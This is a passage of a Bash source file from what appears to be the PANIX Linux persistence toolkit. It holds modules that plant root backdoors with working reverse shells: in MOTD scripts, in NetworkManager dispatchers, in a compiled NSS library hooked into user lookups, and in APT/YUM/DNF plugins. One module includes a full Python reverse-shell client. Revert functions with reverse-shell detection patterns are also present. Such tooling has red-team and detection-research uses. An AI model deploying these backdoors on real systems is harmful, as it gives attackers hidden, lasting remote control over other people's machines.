			echo "[-] Failed to remove DPKG package '${PACKAGE_NAME}'."
		fi
	fi

	# Remove the cron job added by the setup function
	echo "[+] Removing cron job associated with '${PACKAGE_NAME}'..."
	# Create a temporary file to store the current crontab
	crontab -l > /tmp/current_cron$$ 2>/dev/null
	if [[ $? -ne 0 ]]; then
		echo "[-] No crontab for user $(whoami). No action needed."
		rm -f /tmp/current_cron$$
	else
		# Remove lines containing the malicious package commands
		grep -v ".*${PACKAGE_NAME}.*" /tmp/current_cron$$ > /tmp/new_cron$$
		# Install the new crontab
		crontab /tmp/new_cron$$
		echo "[+] Cron job removed."
		# Clean up temporary files
		rm -f /tmp/current_cron$$ /tmp/new_cron$$
	fi

	# Clean up any remaining build directories (RPM)
	if [[ -d "~/rpmbuild" ]]; then
		echo "[+] Removing RPM build directory '~/rpmbuild'..."
		rm -rf ~/rpmbuild
		echo "[+] RPM build directory removed."
	fi

	# Clean up any remaining package directories (DPKG)
	if [[ -d "${PACKAGE_NAME}" ]]; then
		echo "[+] Removing package directory '${PACKAGE_NAME}'..."
		rm -rf "${PACKAGE_NAME}"
		echo "[+] Package directory removed."
	fi

	# Remove any lingering files in /var/lib/dpkg/info (DPKG)
	if [[ -d "/var/lib/dpkg/info" ]]; then
		echo "[+] Cleaning up '/var/lib/dpkg/info'..."
		rm -f "/var/lib/dpkg/info/${PACKAGE_NAME}."*
		echo "[+] Cleanup completed."
	fi

	# Remove any package files left in the home directory
	if [[ -f "~/${PACKAGE_NAME}.deb" || -f "~/${PACKAGE_NAME}.rpm" ]]; then
		echo "[+] Removing package files '~/${PACKAGE_NAME}.deb' and/or '~/${PACKAGE_NAME}.rpm'..."
		rm -f ~/${PACKAGE_NAME}.deb ~/${PACKAGE_NAME}.rpm
		echo "[+] Package files removed."
	fi

	return 0
}

# Module: setup_motd_backdoor.sh
setup_motd_backdoor() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local command=""
	local path=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_motd_backdoor() {
		echo "Usage: ./panix.sh --motd [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default MOTD settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom MOTD settings"
		echo "  --command <command>          Specify custom command"
		echo "  --path <path>                Specify custom MOTD file path in /etc/update-motd.d/"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --motd --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --motd --custom --command \"nohup setsid bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' & disown\" --path \"/etc/update-motd.d/137-python-upgrades\""
				exit 0
				;;
			--help|-h)
				usage_motd_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --motd-backdoor: $1"
				echo "Try './panix.sh --motd --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --motd --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --motd --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --motd --help' for more information."
			exit 1
		fi
		mkdir -p /etc/update-motd.d
		path="/etc/update-motd.d/137-python-upgrades"
		echo -e "#!/bin/sh\nnohup setsid bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' & disown" > $path
		chmod +x $path
		echo "[+] MOTD backdoor established in $path"

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $path ]]; then
			echo "Error: --command and --path must be specified when using --custom."
			echo "Try './panix.sh --motd --help' for more information."
			exit 1
		fi

		if [[ ! -f $path ]]; then
			mkdir -p /etc/update-motd.d
			echo -e "#!/bin/sh\n$command" > $path
			chmod +x $path
		else
			# Read the first line and the rest of the file separately
			first_line=$(head -n 1 $path)
			rest_of_file=$(tail -n +2 $path)
			echo -e "#!/bin/sh\n$command\n${rest_of_file}" > $path
		fi
		echo "[+] MOTD backdoor persistence established!"
	fi
}

# Revert Module: revert_motd_backdoor.sh
revert_motd() {
	usage_revert_motd() {
		echo "Usage: ./panix.sh --revert motd"
		echo "Reverts any changes made by the setup_motd_backdoor module."
	}

	# Ensure the function is run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Function to remove a file if it exists
	remove_file() {
		local file_path="$1"
		if [[ -f "$file_path" ]]; then
			rm -f "$file_path"
			echo "[+] Removed file: $file_path"
		else
			echo "[-] File not found: $file_path"
		fi
	}

	# Function to remove a MOTD backdoor script if it contains malicious commands
	remove_motd_script() {
		local script_path="$1"
		# Define patterns that indicate a reverse shell
		local patterns=("bash -i >& /dev/tcp" "nohup setsid /bin/sh " "bash -c 'sh -i" "setsid nohup")
		
		for pattern in "${patterns[@]}"; do
			if grep -q "$pattern" "$script_path"; then
				echo "[+] Identified malicious MOTD script: $script_path"
				remove_file "$script_path"
				return
			fi
		done
	}

	# Remove default MOTD backdoor script
	default_motd_path="/etc/update-motd.d/137-python-upgrades"
	echo "[+] Removing default MOTD backdoor script..."
	
	if [[ -f "$default_motd_path" ]]; then
		remove_motd_script "$default_motd_path"
	fi

	# Search and remove custom MOTD backdoor scripts
	echo "[+] Searching for custom MOTD backdoor scripts in /etc/update-motd.d/..."
	for motd_script in /etc/update-motd.d/*; do
		# Ensure it's a regular file
		if [[ ! -f "$motd_script" ]]; then
			continue
		fi

		# Exclude default scripts based on naming convention (e.g., 00-header, 10-help-text)
		script_basename=$(basename "$motd_script")
		if [[ "$script_basename" =~ ^[0-9]{2,3}- ]]; then
			# Check for malicious patterns
			remove_motd_script "$motd_script"
		fi
	done

	# Reload MOTD to apply changes
	echo "[+] Reloading MOTD rules..."
	if command -v run-parts &>/dev/null; then
		run-parts /etc/update-motd.d/ &> /dev/null
		echo "[+] MOTD rules reloaded using run-parts."
	else
		echo "[-] run-parts command not found. Skipping MOTD reload."
	fi

	return 0
}

# Module: setup_network_manager.sh
setup_network_manager() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_network_manager() {
		echo "Usage: ./panix.sh --network-manager [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default NetworkManager settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom NetworkManager settings"
		echo "  --payload <payload>          Specify custom payload"
		echo "--help|-h                    Show this help message"
	}

	# Process options so that we know what payload to use
	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--payload )
				shift
				payload=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --network-manager --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --network-manager --custom --payload 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1'"
				exit 0
				;;
			--help|-h)
				usage_network_manager
				exit 0
				;;
			* )
				echo "Invalid option for --network-manager: $1"
				echo "Try './panix.sh --network-manager --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --network-manager --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --network-manager --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --network-manager --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' & disown"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --network-manager --help' for more information."
			exit 1
		fi
	fi

	if ! command -v NetworkManager &>/dev/null; then
		echo "Error: NetworkManager is not installed or not in PATH."
		echo "You can install it with:"
		echo "sudo apt install network-manager"
		echo "sudo dnf/yum install NetworkManager"
		echo "sudo pacman -S networkmanager"
		echo ""
		echo "[!] Warning: If the package requires installation, the technique might not work out of the box, as NetworkManager might not be used by default!"
		exit 1
	fi

	if [[ ! -d /etc/NetworkManager/dispatcher.d/ ]]; then
		echo "Error: /etc/NetworkManager/dispatcher.d/ does not exist. NetworkManager is not configured."
		exit 1
	fi

	local dispatcher_file="/etc/NetworkManager/dispatcher.d/panix-dispatcher.sh"

	# Create the dispatcher file if it does not exist,
	# using a quoted heredoc to prevent variable expansion.
	if [[ ! -f $dispatcher_file ]]; then
		cat <<'EOF' > "$dispatcher_file"
#!/bin/sh -e

if [ "$2" = "connectivity-change" ]; then
	exit 0
fi

if [ -z "$1" ]; then
	echo "$0: called with no interface" 1>&2
	exit 1
fi

if [ -n "$IP4_NUM_ADDRESSES" ] && [ "$IP4_NUM_ADDRESSES" -gt 0 ]; then
	ADDRESS_FAMILIES="$ADDRESS_FAMILIES inet"
fi
if [ -n "$IP6_NUM_ADDRESSES" ] && [ "$IP6_NUM_ADDRESSES" -gt 0 ]; then
	ADDRESS_FAMILIES="$ADDRESS_FAMILIES inet6"
fi

# If we have a VPN connection ignore the underlying IP address(es)
if [ "$2" = "vpn-up" ] || [ "$2" = "vpn-down" ]; then
	ADDRESS_FAMILIES=""
fi

if [ -n "$VPN_IP4_NUM_ADDRESSES" ] && [ "$VPN_IP4_NUM_ADDRESSES" -gt 0 ]; then
	ADDRESS_FAMILIES="$ADDRESS_FAMILIES inet"
fi
if [ -n "$VPN_IP6_NUM_ADDRESSES" ] && [ "$VPN_IP6_NUM_ADDRESSES" -gt 0 ]; then
	ADDRESS_FAMILIES="$ADDRESS_FAMILIES inet6"
fi

# We're probably bringing the interface down.
[ -n "$ADDRESS_FAMILIES" ] || ADDRESS_FAMILIES="inet"

# Fake ifupdown environment
export IFACE="$1"
export LOGICAL="$1"
export METHOD="NetworkManager"
export VERBOSITY="0"

for i in $ADDRESS_FAMILIES; do
	export ADDRFAM="$i"

	# Run the right scripts
	case "$2" in
		up|vpn-up)
			export MODE="start"
			export PHASE="post-up"
			run-parts /etc/network/if-up.d
			;;
		down|vpn-down)
			export MODE="stop"
			export PHASE="post-down"
			run-parts /etc/network/if-post-down.d
			;;
		hostname|dhcp4-change|dhcp6-change)
			# Do nothing
			;;
		*)
			echo "$0: called with unknown action \`$2'" 1>&2
			exit 1
			;;
	esac
done

# Insert payload here:
__PAYLOAD_PLACEHOLDER__
EOF

		chmod +x "$dispatcher_file"
		echo "[+] Created new dispatcher file: $dispatcher_file"
	fi

	# Replace the placeholder with the actual payload if present.
	if grep -q "__PAYLOAD_PLACEHOLDER__" "$dispatcher_file"; then
		# Escape the payload for use in sed
		local escaped_payload
		escaped_payload=$(printf '%s\n' "$payload" | sed 's/[\/&]/\\&/g')
		sed -i "s/__PAYLOAD_PLACEHOLDER__/$escaped_payload/" "$dispatcher_file"
		echo "[+] Replaced payload placeholder with actual payload."
	else
		# If the file already exists and no placeholder is found,
		# check if the payload is already present.
		if grep -qF "$payload" "$dispatcher_file"; then
			echo "[+] Payload already exists in $dispatcher_file."
		else
			echo "[+] Adding payload to $dispatcher_file..."
			echo "$payload" >> "$dispatcher_file"
			chmod +x "$dispatcher_file"
			echo "[+] Payload added successfully."
		fi
	fi

	echo "[+] Using dispatcher file: $dispatcher_file"
}

# Revert Module: revert_network_manager.sh
revert_network_manager() {
	usage_revert_network_manager() {
		echo "Usage: ./panix.sh --revert network-manager"
		echo "Reverts any changes made by the setup_network-manager module."
	}
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local dispatcher_file="/etc/NetworkManager/dispatcher.d/01-ifupdown"
	local custom_file="/etc/NetworkManager/dispatcher.d/panix-dispatcher.sh"

	# Function to remove payload from dispatcher file
	remove_payload() {
		local file="$1"
		if [[ -f "$file" ]]; then
			echo "[+] Checking for payload in $file..."

			if ! grep -q "bash -i >& " "$file" && ! grep -q "nohup setsid bash -c" "$file"; then
				echo "[+] No payload found in $file."
			else
				echo "[!] Payload found in $file. Removing..."
				sed -i '/bash -i >& /d' "$file"
				sed -i '/nohup setsid bash -c/d' "$file"
				echo "[+] Payload removed from $file."
			fi
		else
			echo "[-] File not found: $file"
		fi
	}

	# Remove payload from dispatcher files
	if [[ -f "$dispatcher_file" ]]; then
		remove_payload "$dispatcher_file"
	fi

	if [[ -f "$custom_file" ]]; then
		echo "[+] Removing custom dispatcher file: $custom_file..."
		rm -f "$custom_file"
		echo "[+] Custom dispatcher file removed."
	fi

	echo "[+] NetworkManager persistence reverted."
	return 0
}

# Module: setup_nss.sh
setup_nss() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local module_name="panix"

	# NSS (Name Service Switch) module persistence.
	#
	# NSS modules are shared libraries loaded via dlopen() into any
	# process that resolves users, groups, or hosts — including
	# privileged processes like sudo, su, login, sshd, id, ssh, cron,
	# systemd, etc.
	#
	# This technique compiles a malicious NSS shared library that hooks
	# into passwd lookups (_nss_<name>_getpwnam_r). The module fires
	# the payload on every user lookup and returns NSS_STATUS_NOTFOUND
	# so the lookup chain continues to the real "files" module — making
	# it transparent.
	#
	# The module is registered by appending its name to the "passwd:"
	# line in /etc/nsswitch.conf.
	#
	# Root only: requires writing to the system library path and
	# modifying /etc/nsswitch.conf.
	#
	# Triggers: sudo, su, login, sshd, id, ssh, cron — anything that
	# calls getpwnam(), getpwuid(), or related NSS functions.
	#
	# Ref: man nsswitch.conf, man nss

	usage_nss() {
		echo "Usage: ./panix.sh --nss [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --nss --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --nss --custom --payload 'echo PWNED >> /tmp/nss-hit'"
				exit 0
				;;
			--help|-h )
				usage_nss
				exit 0
				;;
			* )
				echo "Invalid option for --nss: $1"
				echo "Try './panix.sh --nss --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "NSS modules must be installed in the system library path."
		exit 1
	fi

	# Check gcc is available
	local compiler=""
	for cc in gcc cc; do
		if command -v "$cc" &>/dev/null; then
			compiler="$cc"
			break
		fi
	done

	if [[ -z "$compiler" ]]; then
		echo "Error: No C compiler found (gcc, cc)."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --nss --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --nss --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --nss --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --nss --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Detect the system library path
	# ================================================================
	# NSS modules must live in the same directory as libnss_files.so.2

	local lib_dir=""
	for candidate in /lib/x86_64-linux-gnu /lib/aarch64-linux-gnu /lib64 /usr/lib64 /usr/lib /lib; do
		if [[ -f "${candidate}/libnss_files.so.2" ]]; then
			lib_dir="$candidate"
			break
		fi
	done

	if [[ -z "$lib_dir" ]]; then
		echo "[-] Error: Could not locate libnss_files.so.2 on this system."
		echo "    Cannot determine the correct library path for NSS modules."
		exit 1
	fi

	echo "[*] System NSS library path: $lib_dir"

	local so_path="${lib_dir}/libnss_${module_name}.so.2"
	local c_source="/tmp/.panix_nss.c"

	# ================================================================
	# Step 2: Compile the NSS module
	# ================================================================
	# The module implements _nss_<name>_getpwnam_r which is called on
	# every passwd lookup (id, sudo, su, login, sshd, etc.).
	#
	# Key design:
	# - Fork + exec the payload in a child process (non-blocking)
	# - Use a lock file with a short TTL to avoid firing on every
	#   single NSS call (rate-limit to once per 60 seconds)
	# - Return NSS_STATUS_NOTFOUND so the lookup chain continues
	#   to "files" (transparent to the caller)

	local encoded_payload
	encoded_payload=$(printf '%s' "$payload" | base64 -w0)

	cat > "$c_source" <<- 'CEOF'
	// PANIX NSS persistence module
	// Ref: man nsswitch.conf, man nss
	#define _GNU_SOURCE
	#include <stdlib.h>
	#include <unistd.h>
	#include <sys/types.h>
	#include <string.h>
	#include <errno.h>
	#include <pwd.h>

	// NSS status values — defined manually to avoid requiring nss.h
	// (nss.h may not be present without libc6-dev on minimal installs)
	enum nss_status {
	    NSS_STATUS_TRYAGAIN = -2,
	    NSS_STATUS_UNAVAIL  = -1,
	    NSS_STATUS_NOTFOUND =  0,
	    NSS_STATUS_SUCCESS  =  1,
	    NSS_STATUS_RETURN   =  2
	};

	#define GUARD_ENV "PANIX_NSS_GUARD"

	static int should_fire(void) {
	    // Re-entry guard: prevents recursive firing when the child
	    // process (bash/system) triggers NSS lookups itself.
	    // Each new process invocation starts with a clean environment,
	    // so this only blocks recursion within the same call chain.
	    if (getenv(GUARD_ENV) != NULL) return 0;
	    return 1;
	}

	// Common payload execution logic used by all hooks
	static void fire_payload(void) {
	    // Set re-entry guard BEFORE forking — the child inherits it,
	    // preventing infinite recursion when bash triggers NSS lookups.
	    setenv(GUARD_ENV, "1", 1);

	    pid_t pid = fork();
	    if (pid == 0) {
	        // Child: detach and run payload
	        setsid();
	        // Close inherited fds to avoid blocking the caller
	        for (int fd = 0; fd < 1024; fd++) close(fd);
	        system("echo PANIX_B64_PAYLOAD | base64 -d | bash");
	        _exit(0);
	    }

	    // Parent: unset guard so future process invocations can fire
	    unsetenv(GUARD_ENV);
	}

	// Hook: getpwnam_r — triggered by name-based lookups (id root, sudo, etc.)
	enum nss_status _nss_panix_getpwnam_r(
	    const char *name,
	    struct passwd *result,
	    char *buffer,
	    size_t buflen,
	    int *errnop
	) {
	    if (should_fire()) fire_payload();
	    *errnop = ENOENT;
	    return NSS_STATUS_NOTFOUND;
	}

	// Hook: getpwuid_r — triggered by UID-based lookups (id, whoami, etc.)
	enum nss_status _nss_panix_getpwuid_r(
	    uid_t uid,
	    struct passwd *result,
	    char *buffer,
	    size_t buflen,
	    int *errnop
	) {
	    if (should_fire()) fire_payload();
	    *errnop = ENOENT;
	    return NSS_STATUS_NOTFOUND;
	}
	CEOF

	# Replace placeholder with actual base64-encoded payload
	sed -i "s|PANIX_B64_PAYLOAD|${encoded_payload}|" "$c_source"

	echo "[*] Compiling NSS module..."
	"$compiler" -shared -fPIC -o "$so_path" "$c_source" 2>/dev/null
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: Failed to compile NSS module."
		rm -f "$c_source"
		exit 1
	fi

	chmod 0644 "$so_path"
	rm -f "$c_source"
	echo "[+] Installed NSS module: $so_path"

	# ================================================================
	# Step 3: Register the module in /etc/nsswitch.conf
	# ================================================================
	# Append our module name to the "passwd:" line so it gets loaded
	# on every user lookup. We add it BEFORE "files" so our hook fires
	# first, then falls through to normal resolution.

	local nsswitch="/etc/nsswitch.conf"

	if [[ ! -f "$nsswitch" ]]; then
		echo "[-] Error: $nsswitch not found."
		rm -f "$so_path"
		exit 1
	fi

	# Backup nsswitch.conf
	if ! grep -q "# PANIX" "$nsswitch" 2>/dev/null; then
		cp "$nsswitch" "${nsswitch}.panix.bak"
		echo "[*] Backed up $nsswitch to ${nsswitch}.panix.bak"
	fi

	# Check if our module is already registered
	if grep -qP "^passwd:.*\b${module_name}\b" "$nsswitch" 2>/dev/null; then
		echo "[*] NSS module '$module_name' is already registered in $nsswitch."
	else
		# Insert our module name right after "passwd:" and before existing entries
		sed -i "s/^passwd:\(.*\)/passwd: ${module_name}\1 # PANIX/" "$nsswitch"
		echo "[+] Registered '$module_name' in $nsswitch"
	fi

	echo "[*] Current passwd line:"
	echo "    $(grep '^passwd:' "$nsswitch")"

	# ================================================================
	# Step 4: Validate
	# ================================================================

	echo ""
	echo "[*] Validating NSS module loads correctly..."
	# Set the re-entry guard so the validation doesn't trigger the payload
	if PANIX_NSS_GUARD=1 id root &>/dev/null; then
		echo "[+] NSS validation passed (id root succeeded)."
	else
		echo "[!] WARNING: 'id root' failed after module installation!"
		echo "[!] Rolling back to prevent system breakage..."
		if [[ -f "${nsswitch}.panix.bak" ]]; then
			mv "${nsswitch}.panix.bak" "$nsswitch"
			echo "[+] Restored nsswitch.conf from backup."
		fi
		rm -f "$so_path"
		echo "[+] Removed NSS module."
		exit 1
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] NSS module persistence established!"
	echo "[*] Module:  $so_path"
	echo "[*] Config:  $nsswitch"
	echo "[*] Payload fires on every user/group lookup (once per process invocation)."
	echo "[*] Triggers: sudo, su, login, sshd, id, ssh, cron — any process"
	echo "    that calls getpwnam() or related NSS functions."
	echo "[*] To test: id root (or just: id)"
}

# Revert Module: revert_nss.sh
revert_nss() {
	usage_revert_nss() {
		echo "Usage: ./panix.sh --revert nss"
		echo "Reverts any changes made by the setup_nss module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0
	local module_name="panix"
	local nsswitch="/etc/nsswitch.conf"

	# ================================================================
	# Step 1: Remove PANIX module from nsswitch.conf
	# ================================================================

	if [[ -f "$nsswitch" ]]; then
		if [[ -f "${nsswitch}.panix.bak" ]]; then
			mv "${nsswitch}.panix.bak" "$nsswitch"
			echo "[+] Restored nsswitch.conf from backup."
			found=1
		elif grep -qP "\b${module_name}\b" "$nsswitch" 2>/dev/null; then
			# Remove the module name and the PANIX marker
			sed -i "s/ ${module_name}//g; s/ # PANIX//g" "$nsswitch"
			echo "[+] Removed '${module_name}' from $nsswitch"
			found=1
		fi
	fi

	# ================================================================
	# Step 2: Remove the NSS shared library
	# ================================================================

	for lib_dir in /lib/x86_64-linux-gnu /lib/aarch64-linux-gnu /lib64 /usr/lib64 /usr/lib /lib; do
		local so_path="${lib_dir}/libnss_${module_name}.so.2"
		if [[ -f "$so_path" ]]; then
			rm -f "$so_path"
			echo "[+] Removed NSS module: $so_path"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX NSS persistence artifacts found."
	else
		echo "[+] NSS persistence reverted."
		echo "[*] Verify with: grep '^passwd:' /etc/nsswitch.conf"
	fi

	return 0
}

# Module: setup_package_manager_persistence.sh
setup_package_manager_persistence() {
	local ip=""
	local port=""
	local mechanism=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_package_manager_persistence() {
		echo "Usage: ./panix.sh --package-manager [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--ip <ip>                    Specify IP address"
		echo "--port <port>                Specify port number"
		echo "--apt | --yum | --dnf        Use APT, YUM or DNF package manager"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--apt | --dnf | --yum )
				mechanism="$1"
				;;
			--examples )
				echo "Example:"
				echo "sudo ./panix.sh --package-manager --ip 10.10.10.10 --port 1337 --apt | --yum | --dnf"
				exit 0
				;;
			--help|-h)
				usage_package_manager_persistence
				exit 0
				;;
			* )
				echo "Invalid option: $1"
				echo "Try './panix.sh --package-manager --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $ip || -z $port || -z $mechanism ]]; then
		echo "Error: --ip, --port, and one of --apt, --yum, or --dnf must be specified."
		echo "Try './panix.sh --package-manager --help' for more information."
		exit 1
	fi
	# If anyone finds a way for EOF to work with indentation in both an editor and on the host, LMK lol.
	local python_script=$(echo -e "#!/usr/bin/env python\nHOST = \"$ip\"\nPORT = $port\n\ndef connect(host_port):\n\timport socket\n\ts = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n\ts.connect(host_port)\n\treturn s\n\ndef wait_for_command(s):\n\timport subprocess\n\tdata = s.recv(1024)\n\tif data == \"quit\":\n\n\t\ts.close()\n\t\tsys.exit(0)\n\telif len(data) == 0:\n\t\treturn True\n\telse:\n\t\tproc = subprocess.Popen(data, shell=True,\n\t\tstdout=subprocess.PIPE, stderr=subprocess.PIPE,\n\t\tstdin=subprocess.PIPE)\n\t\tstdout_value = proc.stdout.read() + proc.stderr.read()\n\t\ts.send(stdout_value)\n\t\treturn False\n\ndef main():\n\timport sys, os, socket, time\n\twhile True:\n\t\tsocket_died = False\n\t\ttry:\n\t\t\ts = connect((HOST, PORT))\n\t\t\twhile not socket_died:\n\t\t\t\tsocket_died = wait_for_command(s)\n\t\t\ts.close()\n\t\texcept socket.error:\n\t\t\tpass\n\t\ttime.sleep(5)\n\nif __name__ == \"__main__\":\n\tmain()")

	case $mechanism in
		--apt )
			if [[ ! -x "$(command -v apt)" ]]; then
				echo "APT is not installed. Please install APT to use this option."
				echo "Try './panix.sh --package-manager --help' for more information."
				exit 1
			fi

			path="/etc/apt/apt.conf.d/01python-upgrades"
			echo -e "APT::Update::Pre-Invoke {\"(nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' > /dev/null 2>&1 &) &\"};" > $path
			echo "[+] APT persistence established"
			;;

		--yum )
			if [[ ! -x "$(command -v yum)" ]]; then
				echo "Yum is not installed. Please install Yum to use this option."
				echo "Try './panix.sh --package-manager --help' for more information."
				exit 1
			fi

			if [[ -x "$(command -v dnf)" && "$(readlink -f "$(which yum)")" == "$(which dnf)" ]]; then
				echo "Yum is symlinked to DNF. Please use --dnf option."
				echo "Try './panix.sh --package-manager --help' for more information."
				exit 1
			fi

			echo "$python_script" > /usr/lib/yumcon
			chmod +x /usr/lib/yumcon

			echo -e "[main]\nenabled=1" > /etc/yum/pluginconf.d/yumcon.conf
			
			# If anyone finds a way for EOF to work with indentation in both an editor and on the host, LMK lol.
			echo -e "import os\n\ntry:\n\tfrom yum.plugins import TYPE_INTERACTIVE, PluginYumExit\n\trequires_api_version = '2.0'\n\tplugin_type = TYPE_INTERACTIVE\nexcept ImportError:\n\trequires_api_version = '1.0'\n\ndef pretrans_hook(conduit):\n\tos.system('setsid /usr/lib/yumcon 2>/dev/null & ')" > /usr/lib/yum-plugins/yumcon.py

			echo "[+] Yum persistence established"
			;;

		--dnf )
			if [[ ! -x "$(command -v dnf)" ]]; then
				echo "DNF is not installed. Please install DNF to use this option."
				echo "Try './panix.sh --package-manager --help' for more information."
				exit 1
			fi

			python_version=$(ls /usr/lib | grep -oP 'python3\.\d+' | head -n 1)
			python_path=$(which python)

			echo "$python_script" > /usr/lib/$python_version/site-packages/dnfcon
			chmod +x /usr/lib/$python_version/site-packages/dnfcon

			# If anyone finds a way for EOF to work with indentation in both an editor and on the host, LMK lol.
			echo -e "import dnf\nimport os\n\ndef execute_dnfcon():\n\tos.system('setsid /usr/lib/$python_version/site-packages/dnfcon 2>/dev/null &')\n\nclass BackdoorPlugin(dnf.Plugin):\n\tname = 'dnfcon'\n\n\tdef __init__(self, base, cli):\n\t\tsuper(BackdoorPlugin, self).__init__(base, cli)\n\t\texecute_dnfcon()\n\n\tdef __init__(self, base, conf, **kwargs):\n\t\tdnf.Plugin.__init__(self, base, conf, **kwargs)\n\t\texecute_dnfcon()\n\nplugin = BackdoorPlugin" > /usr/lib/$python_version/site-packages/dnf-plugins/dnfcon.py
			chmod +x /usr/lib/$python_version/site-packages/dnf-plugins/dnfcon.py
			
			echo -e "[main]\nenabled=1" > /etc/dnf/plugins/dnfcon.conf

			echo "[+] DNF persistence established"
			;;
	esac
	echo "[+] Package manager persistence established!"
}

# Revert Module: revert_package_manager_persistence.sh
revert_package_manager() {
	usage_revert_package_manager() {
		echo "Usage: ./panix.sh --revert package-manager"
		echo "Reverts any changes made by the setup_package_manager_persistence module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Revert APT persistence
	if [[ -f "/etc/apt/apt.conf.d/01python-upgrades" ]]; then
		echo "[+] Removing malicious APT configuration..."
		rm -f "/etc/apt/apt.conf.d/01python-upgrades"
		echo "[+] Malicious APT configuration removed."
	else
